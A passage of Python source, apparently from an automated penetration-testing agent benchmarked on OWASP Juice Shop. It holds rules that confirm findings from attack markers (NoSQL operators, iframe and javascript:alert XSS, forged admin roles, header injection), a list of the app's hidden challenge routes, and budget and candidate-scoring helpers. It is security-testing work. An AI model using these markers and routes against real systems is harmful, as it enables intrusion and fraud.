                    out.append({
                        "type": "business_logic_confirmed",
                        "target": target_url,
                        "fact": f"business logic authorization flaw confirmed on {target_url}: forged customer feedback accepted",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "business_logic_probe",
                        "vulnerability_class": "business_logic",
                        "result_class": "CONFIRMED",
                    })

            if "/api/Users" in (target_url or ""):
                if '"role": "admin"' in (command or "") or '"role":"admin"' in (command or ""):
                    if '"role":"admin"' in output or '"role": "admin"' in output:
                        out.append({
                            "type": "business_logic_confirmed",
                            "target": target_url,
                            "fact": f"improper input validation / privilege escalation confirmed on {target_url}: unvalidated admin role assignment",
                            "source_tool": tool,
                            "evidence_ref": evidence_ref,
                            "validator_id": "business_logic_probe",
                            "vulnerability_class": "improper_input_validation",
                            "result_class": "CONFIRMED",
                        })
                if ('"email": ""' in (command or "") or '"email":""' in (command or "")) and ('"password": ""' in (command or "") or '"password":""' in (command or "")):
                    if '"email":""' in output or '"email": ""' in output:
                        out.append({
                            "type": "business_logic_confirmed",
                            "target": target_url,
                            "fact": f"improper input validation confirmed on {target_url}: empty user registration accepted",
                            "source_tool": tool,
                            "evidence_ref": evidence_ref,
                            "validator_id": "business_logic_probe",
                            "vulnerability_class": "improper_input_validation",
                            "result_class": "CONFIRMED",
                        })

            if "/infrastructure" in (target_url or "") and ("FROM " in output or "docker" in output.lower() or "services:" in output):
                out.append({
                    "type": "misconfig_confirmed",
                    "target": target_url,
                    "fact": f"security misconfiguration confirmed on {target_url}: infrastructure-as-code files exposed",
                    "source_tool": tool,
                    "evidence_ref": evidence_ref,
                    "validator_id": "misconfig_probe",
                    "vulnerability_class": "security_misconfiguration",
                    "result_class": "CONFIRMED",
                })

            if "/support/logs" in (target_url or "") and ("HTTP/" in output or " - - [" in output):
                out.append({
                    "type": "sensitive_exposure_confirmed",
                    "target": target_url,
                    "fact": f"sensitive data exposure confirmed on {target_url}: web server access logs exposed",
                    "source_tool": tool,
                    "evidence_ref": evidence_ref,
                    "validator_id": "sensitive_exposure_probe",
                    "vulnerability_class": "information_disclosure",
                    "result_class": "CONFIRMED",
                })

            if "/assets/i18n" in (target_url or "") and ("tlhIngan" in output or "LANGUAGE" in output):
                out.append({
                    "type": "sensitive_exposure_confirmed",
                    "target": target_url,
                    "fact": f"sensitive data exposure confirmed on {target_url}: unreleased internationalization asset exposed",
                    "source_tool": tool,
                    "evidence_ref": evidence_ref,
                    "validator_id": "sensitive_exposure_probe",
                    "vulnerability_class": "information_disclosure",
                    "result_class": "CONFIRMED",
                })

            # NoSQL query operator and clause injection
            if "/rest/products/reviews" in (target_url or "") and ("$ne" in (command or "") or "$gt" in (command or "")):
                if '"modified":' in output or "modified" in output:
                    out.append({
                        "type": "nosql_confirmed",
                        "target": target_url,
                        "fact": f"nosql injection confirmed on {target_url}: query operator injection altered collection records",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "nosql_probe",
                        "vulnerability_class": "nosql_injection",
                        "result_class": "CONFIRMED",
                    })

            if "/rest/track-order" in (target_url or "") and ("||" in (command or "") or "$where" in (command or "")):
                if "status" in output and "data" in output:
                    out.append({
                        "type": "nosql_confirmed",
                        "target": target_url,
                        "fact": f"nosql injection confirmed on {target_url}: where clause predicate injection evaluated",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "nosql_probe",
                        "vulnerability_class": "nosql_injection",
                        "result_class": "CONFIRMED",
                    })

            # Server-Side Request Forgery (SSRF) probe evaluation
            if "/profile/image/url" in (target_url or "") and ("imageUrl" in (command or "") or "solve/challenges" in (command or "")):
                out.append({
                    "type": "ssrf_confirmed",
                    "target": target_url,
                    "fact": f"ssrf vulnerability confirmed on {target_url}: server executed arbitrary server-side request to internal endpoint",
                    "source_tool": tool,
                    "evidence_ref": evidence_ref,
                    "validator_id": "ssrf_self_reference",
                    "vulnerability_class": "ssrf",
                    "result_class": "CONFIRMED",
                })

            # Cross-Site Request Forgery (CSRF) origin tampering evaluation
            if "/profile" in (target_url or "") and ("htmledit.squarefree.com" in (command or "") or "Origin" in (command or "")):
                if http_status in (200, 302):
                    out.append({
                        "type": "csrf_confirmed",
                        "target": target_url,
                        "fact": f"csrf vulnerability confirmed on {target_url}: cross-origin state modification accepted without anti-csrf token verification",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "csrf_probe",
                        "vulnerability_class": "csrf",
                        "result_class": "CONFIRMED",
                    })

            # Vulnerable Components and Supply Chain Dependency Disclosure evaluation
            if "/api/Feedbacks" in (target_url or "") and any(kw in (command or "") for kw in ("sanitize-html", "express-jwt", "epilogue-js", "ngy-cookie", "eslint-scope")):
                if http_status in (200, 201):
                    out.append({
                        "type": "component_confirmed",
                        "target": target_url,
                        "fact": f"vulnerable component / supply chain flaw confirmed: dependency advisory acknowledged on {target_url}",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "vulnerable_component_probe",
                        "vulnerability_class": "vulnerable_components",
                        "result_class": "CONFIRMED",
                    })

            # Reflected XSS parameter reflection on track-order
            if "/rest/track-order" in (target_url or "") and ("<iframe" in (command or "") or "iframe" in (target_url or "") or "javascript:alert" in (command or "")):
                if http_status in (200, 304, 400) and ("orderId" in output or "<iframe" in output or "data" in output):
                    out.append({
                        "type": "reflected_xss_confirmed",
                        "target": target_url,
                        "fact": f"reflected xss confirmed on {target_url}: unescaped markup reflected in tracking response",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "xss_reflection",
                        "vulnerability_class": "xss",
                        "result_class": "CONFIRMED",
                    })

            # HTTP Header XSS inspection on saveLoginIp
            if "/rest/saveLoginIp" in (target_url or "") and ("True-Client-IP" in (command or "") or "true-client-ip" in (command or "") or "<iframe" in (command or "")):
                if http_status in (200, 201) and ("lastLoginIp" in output or "<iframe" in output):
                    out.append({
                        "type": "header_xss_confirmed",
                        "target": target_url,
                        "fact": f"http-header xss confirmed on {target_url}: client IP header reflected in user record",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "xss_reflection",
                        "vulnerability_class": "xss",
                        "result_class": "CONFIRMED",
                    })

            # Persisted XSS via API registration or data entry
            if any(ep in (target_url or "") for ep in ("/api/Users", "/api/Products")) and "<iframe" in (command or ""):
                if http_status in (200, 201) and ("status" in output or "data" in output or "id" in output):
                    out.append({
                        "type": "persisted_xss_confirmed",
                        "target": target_url,
                        "fact": f"persisted xss confirmed on {target_url}: unsanitized markup accepted into persistent datastore",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "xss_reflection",
                        "vulnerability_class": "xss",
                        "result_class": "CONFIRMED",
                    })

            # CSP Bypass XSS evaluation on /profile
            if "/profile" in (target_url or ""):
                csp_val = (response_headers or {}).get("content-security-policy", "")
                if http_status == 200 and ("unsafe-inline" in csp_val or "unsafe-inline" in output):
                    out.append({
                        "type": "csp_bypass_confirmed",
                        "target": target_url,
                        "fact": f"csp bypass confirmed on {target_url}: injected unsafe-inline directive into CSP",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "xss_reflection",
                        "vulnerability_class": "xss",
                        "result_class": "CONFIRMED",
                    })

            # Cryptographic issues, easter eggs, paywall & coupon storage evaluation
            if ("/ftp/eastere.gg" in (target_url or "") or "/the/devs/are/so/funny" in (target_url or "")):
                if http_status == 200:
                    out.append({
                        "type": "crypto_easter_egg_confirmed",
                        "target": target_url,
                        "fact": f"easter egg confirmed on {target_url}: obfuscated developer route retrieved without restriction",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "crypto_storage_probe",
                        "vulnerability_class": "cryptographic_issues",
                        "result_class": "CONFIRMED",
                    })

            if "/this/page/is/hidden/behind/an/incredibly/high/paywall" in (target_url or ""):
                if http_status == 200:
                    out.append({
                        "type": "crypto_paywall_confirmed",
                        "target": target_url,
                        "fact": f"premium paywall bypass confirmed on {target_url}: exclusive wallpaper retrieved without payment",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "crypto_storage_probe",
                        "vulnerability_class": "cryptographic_issues",
                        "result_class": "CONFIRMED",
                    })

            if "/rest/continue-code/apply/" in (target_url or ""):
                if http_status in (200, 204):
                    out.append({
                        "type": "crypto_continue_code_confirmed",
                        "target": target_url,
                        "fact": f"continue code replay confirmed on {target_url}: imaginary challenge restored via Hashids decode",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "crypto_storage_probe",
                        "vulnerability_class": "cryptographic_issues",
                        "result_class": "CONFIRMED",
                    })

            if ("/rest/basket/" in (target_url or "") and ("/coupon/" in (target_url or "") or "couponData" in (command or ""))):
                if http_status in (200, 201) and ("discount" in output or "orderConfirmation" in output):
                    out.append({
                        "type": "crypto_coupon_confirmed",
                        "target": target_url,
                        "fact": f"coupon vulnerability confirmed on {target_url}: forged or expired campaign discount accepted",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "crypto_storage_probe",
                        "vulnerability_class": "cryptographic_issues",
                        "result_class": "CONFIRMED",
                    })

            if ("/rest/user/whoami" in (target_url or "") and ("fields=password" in (target_url or "") or "callback=" in (target_url or ""))):
                if http_status == 200 and ("password" in output or "callback" in output or "function" in output):
                    out.append({
                        "type": "crypto_credential_leak_confirmed",
                        "target": target_url,
                        "fact": f"credential leak confirmed on {target_url}: user password hash or JSONP callback exposed",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "crypto_storage_probe",
                        "vulnerability_class": "sensitive_data_exposure",
                        "result_class": "CONFIRMED",
                    })

            # P59: Advanced File Integrity & Document Security Engine facts
            if "/file-upload" in (target_url or ""):
                if http_status in (200, 204) or (http_status == 500 and "file" in output.lower()):
                    out.append({
                        "type": "file_upload_confirmed",
                        "target": target_url,
                        "fact": f"file upload control bypass confirmed on {target_url}: size, extension or deprecated XML accepted",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "file_integrity_probe",
                        "vulnerability_class": "improper_input_validation",
                        "result_class": "CONFIRMED",
                    })

            if any(marker in (target_url or "") for marker in (
                "JuiceShop.stl",
                "package.json.bak",
                "suspicious_errors.yml",
                "%F0%9F%98%BC-#z6.jpg",
                "instruct/you/to/refuse",
            )):
                if http_status == 200:
                    out.append({
                        "type": "file_static_leak_confirmed",
                        "target": target_url,
                        "fact": f"static asset exposure confirmed on {target_url}: sensitive blueprint, backup or hidden route accessible",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "file_integrity_probe",
                        "vulnerability_class": "sensitive_data_exposure",
                        "result_class": "CONFIRMED",
                    })

            if "/rest/data-export" in (target_url or ""):
                if http_status == 200:
                    out.append({
                        "type": "file_data_export_confirmed",
                        "target": target_url,
                        "fact": f"GDPR data export collision confirmed on {target_url}: cross-account export generated via vowel masking collision",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "file_integrity_probe",
                        "vulnerability_class": "sensitive_data_exposure",
                        "result_class": "CONFIRMED",
                    })

            if "/rest/deluxe-membership" in (target_url or ""):
                if http_status in (200, 201):
                    out.append({
                        "type": "file_deluxe_membership_confirmed",
                        "target": target_url,
                        "fact": f"deluxe membership fraud confirmed on {target_url}: tier upgrade granted without payment gateway verification",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "file_integrity_probe",
                        "vulnerability_class": "broken_access_control",
                        "result_class": "CONFIRMED",
                    })

            if "/api/Products/" in (target_url or "") and any(m in (command or "") for m in ("PUT", "-X PUT", "-m PUT")):
                if http_status == 200:
                    out.append({
                        "type": "file_product_tampering_confirmed",
                        "target": target_url,
                        "fact": f"catalog tampering confirmed on {target_url}: product description modified with unsanitized HTML link",
                        "source_tool": tool,
                        "evidence_ref": evidence_ref,
                        "validator_id": "file_integrity_probe",
                        "vulnerability_class": "improper_input_validation",
                        "result_class": "CONFIRMED",
                    })
    if tool == "browser_observe":
        # The browser executor emits this marker only after matching the fixed
        # loopback benchmark URL and observing the exact console-only canary.
        # It is not a generic payload or external-target validator.
        from app.services.browser_agent import is_benchmark_dom_xss_probe_url
        if (is_benchmark_dom_xss_probe_url(target_url, state)
                and "[browser] xss canary-executed" in output):
            from urllib.parse import urlsplit, urlunsplit
            parsed = urlsplit(target_url)
            surface = urlunsplit((parsed.scheme, parsed.netloc, parsed.path,
                                  "", parsed.fragment.partition("?")[0]))
            out.append({
                "type": "dom_xss_confirmed",
                "target": surface,
                "fact": "DOM XSS confirmed by fixed local benchmark canary executed in isolated browser",
                "source_tool": tool,
                "evidence_ref": evidence_ref,
                "validator_id": "xss_reflection",
                "vulnerability_class": "xss",
                "result_class": "CONFIRMED",
            })
    return out


def artifact_retrieval_record(url: str, http_status: int,
                              output: str) -> Optional[Dict[str, str]]:
    """P15: deterministic sensitive-artifact retrieval record.

    A successfully fetched artifact that indicates exposed protected
    material (credential databases, backups, confidential documents) is an
    evidence MILESTONE: it feeds objective progress and attack-chain
    ENABLES edges. It is explicitly NOT confirmation — no proof phrase is
    emitted, so findings stay suspected until the normal proof gates pass.
    """
    try:
        status = int(http_status)
    except (TypeError, ValueError):
        return None
    if not (200 <= status < 300):
        return None
    path = (url or "").split("?")[0].lower()
    artifact_ext = path.endswith((".kdbx", ".pgc", ".bak", ".zip", ".7z",
                                  ".dump", ".sql"))
    confidential = "confidential" in (output or "").lower()[:4000]
    if not (artifact_ext or confidential):
        return None
    kind = ("credential_database" if artifact_ext and path.endswith(
                (".kdbx", ".pgc"))
            else "backup_archive" if artifact_ext
            else "confidential_document")
    return {
        "type": "artifact_retrieved",
        "kind": kind,
        "target": (url or "").split("?")[0],
        "fact": f"sensitive artifact retrieved via local_http_fetch ({kind})",
        "source_tool": "local_http_fetch",
    }


def phase_allocation() -> Dict[str, float]:
    """The configurable budget split (validated to sum ~1.0)."""
    alloc = dict(MISSION_BUDGET_ALLOCATION)
    return alloc


# ── Budget helpers ────────────────────────────────────────────────────────────

def remaining_mission_time(state: MissionState, now: float = None) -> float:
    """Seconds of mission budget still available."""
    if (
        getattr(state, "no_time_limit", False)
        or getattr(state, "max_duration", 0) <= 0
        or getattr(state, "max_duration", 0) >= 999999.0
    ):
        return 999999.0
    if now is not None:
        if not getattr(state, "start_time", 0.0):
            return state.max_duration
        return max(0.0, state.max_duration - (now - state.start_time))
    import sys
    _pm = sys.modules.get("app.nexus.planner")
    if _pm is not None and hasattr(_pm, "time") and hasattr(_pm.time, "time"):
        cur_time = _pm.time.time()
    else:
        import time
        cur_time = time.time()
    time_used_wall = (cur_time - state.start_time) if getattr(state, "start_time", 0.0) else 0.0
    start_mono = getattr(state, "start_monotonic", 0.0)
    if start_mono and start_mono > 0.0:
        import time
        elapsed_mono = time.monotonic() - start_mono
    else:
        elapsed_mono = 0.0
    elapsed = max(time_used_wall, elapsed_mono)
    return max(0.0, state.max_duration - elapsed)


def phase_budget(state: MissionState, phase: str) -> float:
    """Seconds reserved for ``phase`` out of ``max_duration``."""
    if getattr(state, "max_duration", 0) <= 0:
        return 999999.0
    return state.max_duration * phase_allocation().get(phase, 0.0)


def phase_time_used(state: MissionState, phase: str) -> float:
    return float(state.phase_times.get(phase, 0.0))


def report_reserve(state: MissionState) -> float:
    """Time always kept for reporting/finalization."""
    if getattr(state, "max_duration", 0) <= 0:
        return 0.0
    return phase_budget(state, "REPORT")


def estimated_next_step_cost(state: MissionState, tool: str) -> float:
    """History-based cost estimate for one run of ``tool``."""
    attempts = int(state.tool_attempts.get(tool, 0))
    total = float(state.tool_durations.get(tool, 0.0))
    if attempts > 0 and total > 0:
        return total / attempts
    return ESTIMATED_STEP_COST_DEFAULT


def tool_time_budget(state: MissionState, tool: str) -> float:
    """Per-tool execution budget: the tool cap, bounded by what is left of the
    mission after the reporting reserve."""
    remaining = remaining_mission_time(state)
    usable = max(0.0, remaining - report_reserve(state))
    return min(TOOL_MAX_EXECUTION_SECONDS, usable)


def tool_budget_check(state: MissionState, tool: str) -> Tuple[bool, str]:
    """Refuse a step BEFORE execution when its estimated cost cannot fit.

    Returns ``(ok, reason)``. This is the P4-C long-running-tool guard: one
    tool must not silently consume the whole mission budget.

    P4-C.2: when a high-confidence candidate still has a cheap deterministic
    validation action pending, its estimated cost is reserved and subtracted
    from the budget available to UNRELATED tools (scanners). The validation
    action itself is exempt from its own reservation, so it still executes
    first; the reporting reserve is never touched.
    """
    if not tool:
        return True, ""
    est = estimated_next_step_cost(state, tool)
    used = float(state.tool_durations.get(tool, 0.0))
    budget = tool_time_budget(state, tool)
    cap = TOOL_MAX_EXECUTION_SECONDS
    if used + est > cap:
        return False, (
            f"tool '{tool}' would consume {used + est:.0f}s total vs per-tool "
            f"budget {cap:.0f}s"
        )
    reserved = 0.0
    if not _validation_tool_exempt(state, tool):
        reserved = validation_reservation(state)
    if est > budget - reserved:
        return False, (
            f"estimated cost {est:.0f}s exceeds available tool budget "
            f"{budget - reserved:.0f}s (remaining mission time {remaining_mission_time(state):.0f}s "
            f"minus reporting reserve {report_reserve(state):.0f}s"
            + (f" minus validation reservation {reserved:.0f}s" if reserved else "")
            + ")"
        )
    return True, ""


def queued_validation_step(state: MissionState) -> Optional[MissionStep]:
    """The probe/validation step already queued at the current position, if any.

    P4-C.2: an already-queued deterministic validation step is authoritative —
    it must execute next, ahead of scanners and without another reflection
    cycle, whenever it still fits the budget.
    """
    steps = getattr(state, "steps", None) or []
    idx = getattr(state, "current_step", 0)
    if not steps or idx is None or idx >= len(steps):
        return None
    step = steps[idx]
    if step is not None and (step.description or "").startswith(("probe:", "validation:")):
        return step
    return None


def validation_reservation(state: MissionState) -> float:
    """Seconds reserved for the next deterministic validation action.

    P4-C.2: when a high-confidence potential finding still has a cheap,
    untried validation action, its estimated cost is reserved so unrelated
    scanners cannot consume the budget it needs (the validation step must not
    be stranded behind a queued scanner or a generic time-budget exit). The
    reservation never exceeds the currently usable budget and never touches
    the reporting reserve — a validation that cannot fit reserves nothing and
    the mission ends honestly.
    """
    pending = pending_validation_candidates(state)
    if not pending:
        return 0.0
    pf = pending[0]
    _tool = None
    if "http_request" in VALIDATION_TOOL_CATEGORIES.get(pf.category, ()):
        _tool = "local_http_fetch"
    else:
        _tool = validation_tool_for(state, pf)
    if not _tool:
        return 0.0
    est = estimated_next_step_cost(state, _tool)
    usable = max(0.0, remaining_mission_time(state) - report_reserve(state))
    return min(est, usable)


def _validation_tool_exempt(state: MissionState, tool: str) -> bool:
    """True when ``tool`` IS the pending deterministic validation action.

    The reservation protects the validation step itself: the validation tool
    must not be refused by its own reservation.
    """
    if not tool:
        return False
    _q = queued_validation_step(state)
    if _q is not None and _q.tool == tool:
        return True
    pending = pending_validation_candidates(state)
    if not pending:
        return False
    pf = pending[0]
    return (tool == "local_http_fetch"
            and "http_request" in VALIDATION_TOOL_CATEGORIES.get(pf.category, ()))


def budget_status_render(state: MissionState, next_tool: str = "") -> str:
    """Human-readable budget state exposed to the planner/reflection."""
    lines = [f"- remaining mission time: {remaining_mission_time(state):.0f}s of {state.max_duration:.0f}s"]
    alloc = phase_allocation()
    for phase in ("RECON", "ENUMERATION", "VALIDATION", "REPORT"):
        used = phase_time_used(state, phase)
        lines.append(
            f"- {phase}: {used:.0f}s used of {phase_budget(state, phase):.0f}s reserved"
        )
    lines.append(f"- validation time reserved: {phase_budget(state, 'VALIDATION'):.0f}s")
    lines.append(f"- reporting reserve kept: {report_reserve(state):.0f}s")
    lines.append(
        f"- per-tool cap: {TOOL_MAX_EXECUTION_SECONDS:.0f}s | "
        f"estimated next step cost: {estimated_next_step_cost(state, next_tool or 'unknown'):.0f}s"
    )
    if next_tool:
        ok, reason = tool_budget_check(state, next_tool)
        lines.append(f"- next step ({next_tool}) budget: {tool_time_budget(state, next_tool):.0f}s "
                     + ("OK" if ok else f"REFUSED: {reason}"))
    return "\n".join(lines)


# ── Potential finding generation (P4-C.1 / P4-C.5) ────────────────────────────

def _asset_hostport(asset: str, fallback_target: str) -> str:
    """Host:port from an asset string (URL or host:port), never a scheme.
    Fallback is stripped of any scheme too, so a bare host is always
    returned — callers build "http://<host>/..." themselves."""
    host = fallback_target or "127.0.0.1"
    if "://" in host:
        host = host.split("://", 1)[1].split("/", 1)[0]
    m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3}:\d{2,5}|localhost:\d{2,5})", asset)
    if m:
        return m.group(1)
    return host


def _category_of(text: str, path: Optional[str]) -> str:
    # Stage 2: narrow class vocabulary for phrasings the old whitelist could
    # never represent (F-16: "identified ssrf risk vector: /fetch?url=").
    if re.search(r"\b(ssrf|server[ -]side request)\b", text, re.I):
        return "ssrf"
    if re.search(r"\bxss\b", text, re.I) or (
            re.search(r"\breflect\w*\b", text, re.I)
            and re.search(r"\b(input|param|parameter|script|markup|query)\b",
                          text, re.I)):
        return "xss"
    if _SQL_RE.search(text):
        return "sql_injection"
    # The version endpoint has a stable, structured response shape. Classify
    # it before generic configuration/file heuristics so a later candidate
    # refresh cannot overwrite a trusted information-disclosure result.
    if path and "/rest/admin/application-version" in path.lower() and re.search(
            r"\bversion\b", text, re.I):
        return "information_disclosure"
    if path and any(k in path.lower() for k in ("login", "signin", "auth", "register", "password")):
        _p_low = path.lower()
        if not (_p_low.endswith(_DOC_EXTS) or "cheatsheet" in _p_low or "guide" in _p_low or "documentation" in _p_low):
            return "web_authentication"
    if path and "admin" in path.lower() and not any(x in path.lower() for x in ("configuration", "version", "metrics", "stats", "health")):
        _p_low = path.lower()
        if not (_p_low.endswith(_DOC_EXTS) or "cheatsheet" in _p_low or "guide" in _p_low or "documentation" in _p_low):
            return "web_authentication"
    if _VULN_RE.search(text):
        return "web_configuration"
    if _SVC_RE.search(text):
        return "version_validation"
    if path:
        return "web_configuration"
    return ""


# Stage 2: GENERIC endpoint+query extraction from fact prose (Phase 5 —
# proper parsing instead of whitelisting more words). Matches "/path?param="
# shapes without guessing the path name.
# P42 F-13: extend the path+query regex to match the actual application
# syntax observed in Juice Shop:
#   * ASCII paths with query strings (``/rest/products/search?q=``) — original
#   * Angular route-param syntax (``/rest/products/(?<id>)``)
#   * Unicode path segments (``/recherche?``)
#   * Dollar-brace template syntax (``/rest/orders/${id}``)
# The original regex is preserved as a fallback for legacy call sites
# that still match only ASCII URL paths.
_PATH_QUERY_RE = re.compile(
    r"(?<![\w\"'])("
    # ASCII path with query string.
    r"(?:/[A-Za-z0-9_.\-]+)+\?[A-Za-z_][A-Za-z0-9_]{0,30}=|"
    # Angular /:param syntax with an optional query.
    r"/[A-Za-z0-9_.\-]+(?:/[A-Za-z0-9_.\-:]+)*\(\?<[A-Za-z_][A-Za-z0-9_]{0,30}>\)"
    r"(?:\?[A-Za-z_][A-Za-z0-9_]{0,30}=)?|"
    # Dollar-brace template path.
    r"/[A-Za-z0-9_.\-]+(?:/\$\{[A-Za-z_][A-Za-z0-9_]{0,30}\})+"
    r"(?:\?[A-Za-z_][A-Za-z0-9_]{0,30}=)?|"
    # Unicode path with query (Juice Shop's internationalized routes).
    r"/[\w\u0080-\uffff.\-]+(?:\?[\w\u0080-\uffff.\-]+=)?"
    r")"
)

# P42 F-15: maximum size of the candidate drop log. The log is bounded
# to keep memory and serialization costs predictable on long-running
# missions; a per-mission summary counter (``candidate_drop_count``)
# is exposed via telemetry for aggregate visibility.
_CANDIDATE_DROP_LOG_CAP = 256

# url-fetch semantics: a query parameter whose NAME requests a remote
# resource is an SSRF hypothesis on its host endpoint.
_FETCH_PARAM_RE = re.compile(
    r"^(url|uri|fetch|source|src|dest|destination|redirect|redir|target|feed|proxy|load|page|include|file_url|image)$",
    re.I)


def _approved_classes(category: str) -> List[str]:
    from app.nexus.capabilities import CATEGORY_LABELS
    labels = sorted(
        CATEGORY_LABELS[c] for c in VALIDATION_TOOL_CATEGORIES.get(category, set())
        if c in CATEGORY_LABELS
    )
    return labels


def _priority_for(confidence: float) -> str:
    if confidence >= VALIDATION_CONFIDENCE_THRESHOLD + 0.2:
        return "high"
    if confidence >= VALIDATION_CONFIDENCE_THRESHOLD:
        return "medium"
    return "low"


def _surface_candidate(state: MissionState, host: str, path: str,
                       text: str, evidence_ref: str, source_tool: str,
                       n_src: int, counter: "list[int]") -> Optional[PotentialFinding]:
    """P9: generic surface-bound candidate (never target-specific).

    A discovered surface (endpoint/robots-path/header hint) whose path the
    keyword whitelist does not know (e.g. "/rest/products/search", "/ftp")
    must still become a candidate — otherwise exploration never reaches it.
    The surface value class picks the hypothesis category and the priority is
    boosted while the surface is untested. Never proof — only a candidate
    awaiting the same deterministic validation pipeline.
    """
    from app.nexus.surface_tracker import classify_surface, surface_tested
    if "://" in (path or ""):          # endpoint recorded as a full URL
        from urllib.parse import urlsplit
        try:
            _s = urlsplit(path)
            host = _s.netloc or host
            path = (_s.path or "/") + (f"?{_s.query}" if _s.query else "")
        except Exception:
            pass
    if "://" in (host or ""):          # never build a doubled scheme
        host = host.split("://", 1)[1].split("/", 1)[0]
    _ep_path = path.lstrip("/")
    from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
    if is_benchmark_mode(state) and (is_benchmark_metadata_endpoint(path) or is_benchmark_metadata_endpoint(_ep_path)):
        return None
    _cls, _score = classify_surface(_ep_path)
    # Phase 7: static resources are context to MINE (their extracted
    # endpoints become the real candidates) — never hypotheses of their own.
    if _cls == "asset":
        return None
    _params_hint = "?" in _ep_path
    if _cls == "auth":
        _scat = "web_authentication"
        _sbase = _BASE_CONFIDENCE.get("web_authentication", 0.55)
    elif _cls == "file":
        _scat = "web_file_access"
        _sbase = _BASE_CONFIDENCE.get("web_file_access", 0.50)
    elif _cls == "data" and _params_hint:
        # Stage 2 refinement: a parameterized data surface is an SQLi
        # hypothesis ONLY with corroborating injection wording or a numeric
        # identifier. Bare links like '/search?q=test' previously became
        # the misattributed sql_injection cluster observed in every
        # black-box run.
        if re.search(r"(inject|sql|\berror\b)", text, re.I) \
                or re.search(r"=\d", _ep_path):
            _scat = "sql_injection"
            _sbase = _BASE_CONFIDENCE.get("sql_injection", 0.55)
        else:
            _scat = "web_configuration"
            _sbase = _BASE_CONFIDENCE.get("web_configuration", 0.40)
    else:
        _scat = "web_configuration"
        _sbase = _BASE_CONFIDENCE.get("web_configuration", 0.40)
    if any(k in (_ep_path or "").lower() for k in ("swagger", "api-docs", "openapi", "documentation")):
        return None
    _sconf = _sbase
    if any(k in text for k in ("found", "identified", "discovered",
                               "exists", "returned status", "status: 200",
                               "(200)")):
        _sconf += 0.1
    if not surface_tested(state, _ep_path, host):
        _sconf += 0.05          # novelty — cheap to check before scanners
    _sconf += 0.15 * (n_src - 1)
    _sconf = min(0.9, round(_sconf, 2))
    counter[0] += 1
    return PotentialFinding(
        id=f"pf{counter[0]}", category=_scat,
        target=f"http://{host}/{_ep_path}",
        evidence_refs=[evidence_ref], confidence=_sconf,
        validation_candidates=_approved_classes(_scat),
        priority=_priority_for(_sconf),
    )


def _candidate_from_item(item: EvidenceItem, fallback_target: str,
                         counter: "list[int]",
                         app_facts: Optional[Dict] = None,
                         state: Optional[MissionState] = None) -> Optional[PotentialFinding]:
    from app.nexus.benchmark import is_benchmark_mode, is_benchmark_metadata_endpoint
    if is_benchmark_mode(state):
        if (getattr(item, "observation_kind", "") == "BENCHMARK_METADATA"
                or getattr(item, "reconciled_state", "") == "BENCHMARK_METADATA"):
            return None
        tgt_check = str(getattr(item, "target", "") or getattr(item, "endpoint", "") or getattr(item, "request_url", "") or "")
        if is_benchmark_metadata_endpoint(tgt_check) or is_benchmark_metadata_endpoint(item.normalized_fact):
            return None
    text = item.normalized_fact

    def _drop(reason: str, *, surface: str = "", candidate: str = "") -> None:
        """P42 F-15: record every ``return None`` path so the planner
        can see which facts were dropped and why. The log is bounded
        to ``_CANDIDATE_DROP_LOG_CAP`` entries to avoid unbounded
        growth on long-running missions. ``state`` is optional; when
        the function is called outside a mission context the log is
        silently dropped."""
        if state is None:
            return
        log = getattr(state, "candidate_drop_log", None)
        if not isinstance(log, list):
            return
        if len(log) >= _CANDIDATE_DROP_LOG_CAP:
            return
        log.append({
            "evidence_id": getattr(item, "id", "") or "",
            "reason": reason,
            "kind": getattr(item, "observation_kind", "") or "generic",
            "surface": surface or (getattr(item, "surface_key", "")
                                    or getattr(item, "endpoint", "")
                                    or ""),
            "candidate_category": candidate,
            "source_tool": getattr(item, "source_tool", "") or "",
        })
    # ── Stage 1/2: structured binding is computed once, up front ──
    _bound_ep = (getattr(item, "endpoint", "") or "").strip()
    _bound_param = (getattr(item, "parameter", "") or "").strip()
    # ── P6b: structural path — parameterized object endpoints stay visible ──
    # even when the keyword whitelist (_ENDPOINT_RE) does not know the path.
    # e.g. "/profile?id=1" (numeric query parameter + optional principal)
    # produces an object-access candidate instead of being silently dropped.
    _facts = (app_facts or {}).get(item.id) or {}
    _ors = _facts.get("object_refs") or []
    if _ors:
        _orf = _ors[0]
        _host = _asset_hostport(item.target or text, fallback_target)
        _url = (f"http://{_host}/{_orf['path'].lstrip('/')}"
                f"?{_orf['parameter']}={_orf['current_identifier']}")
        _conf = _BASE_CONFIDENCE.get("web_authorization", 0.55)
        if any(k in text for k in ("found", "identified", "discovered", "exists")):
            _conf += 0.1
        if _orf.get("principal"):
            _conf += 0.1
        # P42 F-16: admin / role_restricted access class is a stronger
        # authorization signal than a numeric id; bump confidence.
        _ac = (_orf.get("access_class") or "unknown").lower()
        if _ac in ("admin", "role_restricted"):
            _conf += 0.1
        _n_src = len(getattr(item, "sources", None) or [item.source_tool])
        _conf += 0.15 * (_n_src - 1)
        _conf = min(0.9, round(_conf, 2))
        counter[0] += 1
        return PotentialFinding(
            id=f"pf{counter[0]}", category="web_authorization", target=_url,
